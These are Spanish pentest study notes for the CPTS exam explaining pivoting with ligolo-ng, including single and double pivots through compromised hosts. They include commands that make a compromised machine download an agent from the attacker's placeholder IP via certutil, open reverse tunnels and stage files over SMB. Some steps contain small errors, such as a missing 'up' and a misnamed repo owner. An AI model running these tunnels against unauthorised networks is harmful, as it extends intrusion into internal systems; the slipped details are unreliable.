
Apuntes de pivoting con ligolo-ng, pensados para el roadmap de CPTS siguiendo un enfoque manual (sin Metasploit). Cubre desde el montaje básico hasta el doble pivot encadenado.

## 1. ¿Qué es ligolo-ng y por qué usarlo?

Ligolo-ng es una herramienta de pivoting que crea un túnel a nivel de red (capa 3) entre tu máquina atacante y una red interna a la que solo tiene acceso la máquina comprometida. A diferencia de proxychains + chisel (que opera a nivel de aplicación, SOCKS), ligolo-ng crea una interfaz de red virtual (`ligolo`) en tu equipo, de forma que puedes lanzar nmap, herramientas de explotación, etc. directamente contra la red interna como si estuvieras físicamente en ella. Esto evita muchos de los problemas de compatibilidad que proxychains tiene con herramientas que no soportan SOCKS nativamente (nmap con SYN scan, por ejemplo).

Ventajas frente a proxychains/chisel:

- No necesitas anteponer `proxychains` a cada comando.
- Soporta escaneos con nmap de forma mucho más fiable (aunque sigue siendo recomendable usar `-sT` en vez de `-sS`).
- El tráfico va por un único túnel TCP/TLS, estable y rápido.

Arquitectura:

- **Proxy**: se ejecuta en tu máquina atacante (Kali/Parrot/Arch). Escucha conexiones de los agentes y expone la interfaz de red virtual.
- **Agent**: binario que se sube y ejecuta en la máquina comprometida (pivote). Se conecta de vuelta al proxy y expone las redes a las que tiene acceso esa máquina.

## 2. Instalación

Descarga los binarios desde las releases de GitHub (`fahrj/ligolo-ng` o el usuario que mantenga el repo activo en ese momento):

```bash
# En tu máquina atacante
wget https://github.com/nicocha30/ligolo-ng/releases/download/vX.Y.Z/ligolo-ng_proxy_linux_amd64.tar.gz
tar xzvf ligolo-ng_proxy_linux_amd64.tar.gz
chmod +x proxy

# El agent para la víctima (normalmente Windows o Linux)
wget https://github.com/nicocha30/ligolo-ng/releases/download/vX.Y.Z/ligolo-ng_agent_windows_amd64.tar.gz
tar xzvf ligolo-ng_agent_windows_amd64.tar.gz
```

Si la máquina pivote es Linux, descarga el agent para linux_amd64; si es Windows, el de windows_amd64.exe.

## 3. Preparar la interfaz virtual

Antes de lanzar el proxy, crea la interfaz TUN en tu atacante:

```bash
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
```

Esto crea la interfaz `ligolo` por la que luego añadirás rutas hacia las redes internas.

## 4. Pivot simple (1 salto)

Escenario: tienes una shell en `HOST-A` (10.10.10.5), que además tiene una segunda tarjeta de red hacia una red interna `172.16.1.0/24` a la que tú no llegas directamente.

**Paso 1 — Lanzar el proxy en el atacante:**

```bash
sudo ./proxy -selfcert
```

Esto levanta el listener en el puerto 11601 (TLS, certificado autofirmado) por defecto.

**Paso 2 — Subir el agent a HOST-A y ejecutarlo:**

```bash
# Transferencia (vía smbserver, python http.server, certutil, etc.)
python3 -m http.server 8000
# En HOST-A (ejemplo Windows):
certutil -urlcache -f http://<TU_IP>:8000/agent.exe agent.exe
```

Ejecuta el agent apuntando a tu proxy:

```powershell
.\agent.exe -connect <TU_IP>:11601 -ignore-cert
```

**Paso 3 — Aceptar la sesión en la consola del proxy:**

En la consola interactiva del proxy verás algo como `[Agent] Received connection from...`. Lista las sesiones y selecciona la que corresponde:

```
ligolo-ng » session
? Specify a session : HOST-A - 10.10.10.5
```

**Paso 4 — Levantar el túnel (start):**

Dentro de la sesión seleccionada:

```
[Agent : HOST-A] » start
```

Esto activa el forwarding de paquetes entre la interfaz `ligolo` de tu atacante y la interfaz de red del agent.

**Paso 5 — Añadir la ruta hacia la red interna:**

Desde otra terminal en tu atacante:

```bash
sudo ip route add 172.16.1.0/24 dev ligolo
```

A partir de aquí puedes atacar directamente la red interna:

```bash
nmap -sT -Pn -p- 172.16.1.10
```

Se recomienda `-sT` (TCP connect) porque ligolo-ng no soporta raw sockets/SYN scan a través del túnel.

## 5. Doble pivot (2 saltos consecutivos)

Escenario ampliado: desde `172.16.1.0/24` descubres una tercera red `192.168.50.0/24`, accesible únicamente desde `HOST-B` (172.16.1.20), una máquina dentro de la primera red pivote, que no tiene conexión directa a tu atacante.

La clave del doble pivot con ligolo-ng es que **el segundo agent no se conecta a tu proxy directamente** (no tiene ruta), sino que debes redirigir el tráfico del segundo agent a través del primer túnel ya establecido.

**Paso 1 — Confirmar que ya tienes el primer pivot activo** (sección 4): ruta a `172.16.1.0/24` añadida y sesión de `HOST-A` con `start` activo.

**Paso 2 — Transferir el agent a HOST-B usando el primer túnel:**

Como ya tienes acceso de red a `172.16.1.20` a través de la interfaz `ligolo`, puedes alcanzar HOST-B directamente (p. ej. por SMB o un servicio web interno) para subirle el agent:

```bash
# Desde tu atacante, ya con la ruta 172.16.1.0/24 activa
impacket-smbserver share $(pwd) -smb2support
```

```powershell
# En HOST-B, copiar el agent desde el share accesible por el túnel
copy \\<TU_IP>\share\agent.exe C:\Windows\Temp\agent.exe
```

**Paso 3 — Crear un listener adicional en el proxy para el segundo agent:**

El segundo agent no puede alcanzar tu IP pública/VPN directamente, así que en lugar de que se conecte él mismo, usamos la función `listener_add` dentro de la sesión del **primer** agent (HOST-A), que crea un listener *en HOST-A* y lo reenvía de vuelta a tu proxy:

```
[Agent : HOST-A] » listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601
```

Esto hace que HOST-A escuche en su puerto 11601 y reenvíe cualquier conexión entrante hacia tu proxy real (a través del túnel ya cifrado que ya existe entre HOST-A y tu atacante).

**Paso 4 — Ejecutar el segundo agent en HOST-B apuntando a HOST-A:**

```powershell
.\agent.exe -connect 172.16.1.5:11601 -ignore-cert
```

(usamos la IP de HOST-A vista desde la red interna, ya que es quien ahora escucha y redirige).

**Paso 5 — Aceptar la nueva sesión y arrancar el túnel:**

En la consola del proxy aparecerá una segunda sesión, correspondiente a HOST-B:

```
ligolo-ng » session
? Specify a session : HOST-B - 172.16.1.20
[Agent : HOST-B] » start --tun ligolo2
```

**Paso 6 — Añadir la ruta a la segunda red interna:**

```bash
sudo ip tuntap add user $USER mode tun ligolo2
sudo ip link set ligolo2
sudo ip route add 192.168.50.0/24 dev ligolo2
```

A partir de este punto, un único `nmap` desde tu atacante puede llegar tanto a `172.16.1.0/24` (primer salto) como a `192.168.50.0/24` (segundo salto), sin tocar proxychains ni anteponer nada a los comandos:

```bash
nmap -sT -Pn -p 445,3389 192.168.50.5
```

Una vez terminado podemos `deshacer` las interfaces creadas

```bash
sudo ip route del 192.168.50.0/24 dev ligolo2
sudo ip link del ligolo2
```

### Resumen del flujo de doble pivot

| Elemento | Rol |
| --- | --- |
| Proxy (atacante) | Recibe conexiones, expone interfaz `ligolo` |
| Agent 1 (HOST-A) | Conecta directo al proxy; además actúa de "repetidor" con `listener_add` |
| Agent 2 (HOST-B) | Conecta a HOST-A (no al proxy); accede a la red más profunda |
| Rutas | `172.16.1.0/24` tras el 1er `start`; `192.168.50.0/24` tras el 2º `start` |

## 6. Comandos útiles dentro de la consola del proxy

```
session               # listar/seleccionar sesiones de agents activos
interface_list         # ver interfaces de red que expone el agent seleccionado
start                  # activar el forwarding de la sesión seleccionada
stop                   # detener el forwarding
listener_add           # crear un listener en el agent que redirige a otro destino
listener_list          # ver listeners activos en el agent
```

Dentro del agent, `interface_list` es clave antes de decidir qué ruta añadir: te dice exactamente qué rangos de red ve esa máquina, evitando añadir rutas a redes que no existen o están mal escritas.

## 7. Troubleshooting común

- **No aparece la sesión del agent**: revisa certificados (`-ignore-cert` en el agent, `-selfcert` en el proxy) y que el puerto 11601 no esté bloqueado por un firewall intermedio.
- **`nmap` no detecta nada por el túnel**: usa siempre `-sT -Pn`, nunca `-sS`, y evita `-sn` (ping scan) ya que ICMP a través del túnel suele fallar o ser poco fiable.
- **El doble pivot no conecta**: verifica que el `listener_add` se ejecutó en la sesión correcta (la del agent intermedio, no en el proxy global) y que la IP usada por el segundo agent es la IP de ese agent intermedio vista *desde la red donde vive el segundo agent*, no tu IP de atacante.
- **Rutas que no funcionan**: comprueba con `ip route` que la ruta apunta a `dev ligolo` y no se solapa con otra ruta ya existente hacia la misma red por otra interfaz (VPN de HTB, por ejemplo).

## 8. Notas para CPTS

- Documenta siempre el diagrama de red (qué máquina ve qué red) antes de montar el pivot; en el examen esto suena simple pero es donde más tiempo se pierde si no se tiene claro.
- Ligolo-ng es compatible con el enfoque manual (sin Metasploit) que se sigue para este roadmap: no sustituye el entendimiento de pivoting manual con SSH -D o chisel, pero es más rápido de operar una vez entendido el concepto de las tres piezas (proxy / agent directo / agent encadenado vía listener_add).
- Para combinarlo con Impacket (psexec.py, wmiexec.py, etc.) sobre la red pivotada, simplemente usa la IP de la máquina objetivo tal cual, ya que el túnel hace el routing de forma transparente — no hace falta anteponer proxychains.